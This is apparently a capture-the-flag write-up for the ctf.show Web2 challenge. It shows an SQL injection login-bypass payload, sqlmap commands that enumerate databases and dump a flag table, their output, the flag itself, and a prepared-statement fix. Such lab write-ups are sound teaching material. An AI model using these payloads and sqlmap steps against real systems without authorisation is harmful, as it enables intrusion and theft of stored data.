# CTFshow Web2 — SQL Injection Login Bypass with sqlmap

![CTF](https://img.shields.io/badge/CTF-ctf.show-blue)
![Category](https://img.shields.io/badge/Category-Web-orange)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![Tool](https://img.shields.io/badge/Tool-sqlmap-red)
![Flag](https://img.shields.io/badge/Flag-ctfshow%7B9a372e32--f6c1--44c7--a199--7373c7266c1b%7D-brightgreen)

## Table of Contents

- [Challenge Overview](#challenge-overview)
- [Reconnaissance](#reconnaissance)
- [Identifying the Injection Point](#identifying-the-injection-point)
- [Exploitation with sqlmap](#exploitation-with-sqlmap)
- [Flag](#flag)
- [Key Takeaways](#key-takeaways)

---

## Challenge Overview

The challenge presents a simple login page with `username` and `password` fields. The goal is to identify an SQL injection vulnerability and extract the flag stored in the database.

**Environment:**
- Web server: Nginx 1.20.1
- Backend: PHP 7.3.11
- Database: MySQL >= 5.0.12 (MariaDB fork)

---

## Reconnaissance

Opening the target URL reveals a minimal login form that POSTs credentials to the same page:

```html
<form method="post">
  Username: <input type="text" name="username">
  Password: <input type="password" name="password">
  <input type="submit" value="Login">
</form>
```

No JavaScript validation, no CAPTCHA — the input goes straight to the server. This is a classic candidate for SQL injection.

---

## Identifying the Injection Point

A quick sanity check with a single quote in the username field:

```
username=admin'&password=test
```

The server returns an abnormal response, confirming the input is unsanitized and interpolated directly into a SQL query. A login-bypass payload confirms exploitability:

```
username=' OR '1'='1'--+&password=test
```

Response: `Welcome, ctfshow` — the application logged us in as the first user in the database. The underlying query is likely:

```sql
SELECT username FROM users WHERE username='$input' AND password='$pass'
```

Injecting `' OR '1'='1'--+` turns it into:

```sql
SELECT username FROM users WHERE username='' OR '1'='1'--+ AND password='test'
-- The AND clause is commented out; OR '1'='1' always evaluates to TRUE
```

---

## Exploitation with sqlmap

With the injection point confirmed, we hand off to **sqlmap** for automated database extraction.

### Step 1 — Enumerate Databases

```bash
sqlmap -u "https://<target>/" \
  --data="username=admin&password=123" \
  --batch \
  --level=3 --risk=2 \
  --dbs
```

**Key flags:**

| Flag | Purpose |
|------|---------|
| `--data` | POST body to inject into |
| `--batch` | Non-interactive mode (auto-accept defaults) |
| `--level=3` | Extend test coverage to HTTP headers and cookies |
| `--risk=2` | Include heavier payloads (UPDATE-based tests) |
| `--dbs` | Enumerate all accessible databases |

**Output:**

```
[INFO] POST parameter 'username' is vulnerable
[INFO] back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)

available databases [6]:
[*] ctftraining
[*] information_schema
[*] mysql
[*] performance_schema
[*] test
[*] web2          <-- target application database
```

sqlmap detected two injection types:

- **UNION query** (3 columns) — fast, in-band extraction
- **Time-based blind** (SLEEP) — fallback when UNION is blocked

### Step 2 — Enumerate Tables in `web2`

```bash
sqlmap -u "https://<target>/" \
  --data="username=admin&password=123" \
  --batch \
  -D web2 --tables
```

**Output:**

```
[2 tables]
+-------+
| flag  |
| users |
+-------+
```

The `flag` table is exactly what we're after.

### Step 3 — Dump the `flag` Table

```bash
sqlmap -u "https://<target>/" \
  --data="username=admin&password=123" \
  --batch \
  -D web2 -T flag --dump
```

**Output:**

```
Table: flag
[1 entry]
+------------------------------------------------+
| flag                                           |
+------------------------------------------------+
| ctfshow{9a372e32-f6c1-44c7-a199-7373c7266c1b} |
+------------------------------------------------+
```

---

## Flag

```
ctfshow{9a372e32-f6c1-44c7-a199-7373c7266c1b}
```

---

## Key Takeaways

### sqlmap Workflow Summary

```
1. Identify POST/GET parameter to test
         ↓
2. --dbs          →  list all databases
         ↓
3. -D <db> --tables  →  list tables in target DB
         ↓
4. -D <db> -T <table> --dump  →  extract data
```

### Why sqlmap Detected 3 Columns

The UNION payload `' UNION ALL SELECT NULL,<payload>,NULL--` works because the original SELECT returns 3 columns. sqlmap discovers this automatically by incrementally increasing the NULL count until no error is returned.

### Injection Type Comparison

| Type | Speed | Requires |
|------|-------|---------|
| UNION query | Fast (single request per value) | Result reflected in response |
| Time-based blind | Slow (1 bit per ~5s request) | No reflection needed |

UNION injection was used here because the username is echoed back in the welcome message — a reflection point sqlmap can leverage for direct data extraction.

### Defense

The fix is a single line: use a **prepared statement**.

```php
// Vulnerable
$query = "SELECT username FROM users WHERE username='$username' AND password='$password'";

// Fixed
$stmt = $pdo->prepare("SELECT username FROM users WHERE username=? AND password=?");
$stmt->execute([$username, $password]);
```

Prepared statements separate code from data at the protocol level — no amount of SQL metacharacters in the input can escape the parameter binding.
